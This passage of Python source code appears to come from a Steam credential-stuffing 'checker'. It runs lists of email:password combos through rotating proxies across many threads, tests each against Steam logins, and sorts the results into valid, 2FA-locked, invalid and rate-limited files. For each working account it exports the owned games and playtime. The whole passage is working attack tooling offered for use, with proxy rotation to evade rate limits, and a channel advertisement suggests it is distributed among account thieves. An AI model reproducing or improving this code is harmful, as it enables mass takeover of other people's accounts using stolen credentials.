            filt_raw = ask("filter proxy? (1=yes 0=no)", default="1")
            try:
                filt = int(filt_raw)
            except ValueError:
                filt = 1
            if filt:
                proxy_list = filter_proxies(raw_proxy)
                if not proxy_list:
                    print(c("  [!] no live proxy — switching to DIRECT", YEL))
            else:
                proxy_list = raw_proxy

    pool = ProxyPool(proxy_list)
    checker = SteamChecker()

    print()
    print(c("  ┌──────────────────────────────────────────────┐", GREY))
    print(c("  │", GREY) + f"  combos  : {c(str(len(combos)), LGREEN):<34}" + c("│", GREY))
    print(c("  │", GREY) + f"  threads : {c(str(threads), LGREEN):<34}" + c("│", GREY))
    mode = "direct / vpn" if not proxy_list else f"{len(proxy_list)} proxy"
    print(c("  │", GREY) + f"  proxy   : {c(mode, LGREEN):<34}" + c("│", GREY))
    print(c("  │", GREY) + f"  channel : {c(CNN, CYAN):<34}" + c("│", GREY))
    print(c("  └──────────────────────────────────────────────┘", GREY))
    print()

    status_ui = TopStatus(total=len(combos))
    status_ui.draw_initial()

    all_results = []
    file_lock = threading.Lock()
    start = time.time()

    with open(GAMES_CSV_FILE, "w", encoding="utf-8", newline="") as gcsv:
        csv.writer(gcsv).writerow(["email", "steamid", "appid", "game", "hours"])

    try:
        with ThreadPoolExecutor(max_workers=threads) as ex:
            futures = {
                ex.submit(process_combo, checker, pool, combo, timeout_login): combo
                for combo in combos
            }
            for fut in as_completed(futures):
                combo = futures[fut]
                res = fut.result()
                st = res.get("status", "ERROR")
                all_results.append(res)
                status_ui.bump(st)
                tracker.remove(combo)

                with file_lock:
                    if st == "VALID":
                        line = format_valid_line(res)
                        status_ui.emit("  [VALID] " + line, LGREEN)
                        try:
                            with open(VALID_FILE, "a", encoding="utf-8") as f:
                                f.write(line + "\n")
                        except Exception:
                            pass
                        if res.get("games_detail"):
                            try:
                                with open(GAMES_CSV_FILE, "a", encoding="utf-8", newline="") as gcsv:
                                    writer = csv.writer(gcsv)
                                    for game in res["games_detail"]:
                                        writer.writerow([
                                            res.get("email", ""),
                                            res.get("steamid", ""),
                                            game.get("appid", ""),
                                            game.get("name", ""),
                                            game.get("hours", 0),
                                        ])
                            except Exception:
                                pass
                    elif st == "2FA":
                        line = f"{combo} | 2FA Locked | steamid={res.get('steamid', '')} | Channel = {CNN}"
                        status_ui.emit("  [2FA] " + line, YEL)
                        try:
                            with open(TWOFA_FILE, "a", encoding="utf-8") as f:
                                f.write(line + "\n")
                        except Exception:
                            pass
                    elif st == "INVALID":
                        status_ui.emit(f"  [BAD] {combo} | InvalidPassword", RED)
                        try:
                            with open(INVALID_FILE, "a", encoding="utf-8") as f:
                                f.write(combo + "\n")
                        except Exception:
                            pass
                    elif st == "RATELIMIT":
                        status_ui.emit(f"  [RATE] {combo} | {res.get('error', '')}", YEL)
                        try:
                            with open(RATELIMIT_FILE, "a", encoding="utf-8") as f:
                                f.write(combo + "\n")
                        except Exception:
                            pass
                    else:
                        status_ui.emit(f"  [ERR] {combo} | {res.get('error', 'error')}", GREY)
                        try:
                            with open(ERR_FILE, "a", encoding="utf-8") as f:
                                f.write(f"{combo}\t{res.get('error', 'error')}\n")
                        except Exception:
                            pass
    finally:
        tracker.flush()
        try:
            with open(JSON_OUT_FILE, "w", encoding="utf-8") as jf:
                json.dump(all_results, jf, indent=2, ensure_ascii=False)
        except Exception:
            pass

    elapsed = time.time() - start
    remaining = len(tracker.snapshot())

    print("\n")
    print(c("  ╔══════════════════════════════════════════════╗", GREEN))

    def boxline(text, color=LGREEN, w=46):
        print(c("  ║", GREEN) + c(text.center(w), color) + c("║", GREEN))

    boxline(f"   DONE  ·  {status_ui.valid} valid  ·  {elapsed:.1f}s")
    boxline(f"   checked {status_ui.checked}  ·  remaining {remaining}", GREY)
    boxline(f"   2fa {status_ui.twofa}  ·  bad {status_ui.invalid}  ·  rate {status_ui.ratelimit}  ·  err {status_ui.err}", GREY)
    boxline(f"   results saved to: {RESULTS_DIR}/", GREY)
    boxline(f"   Channel: {CNN}", CYAN)
    print(c("  ╚══════════════════════════════════════════════╝", GREEN))
    print()


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(c(f"\n\n  stopped by user. progress preserved in {UNCHECKED_FILE}.\n", YEL))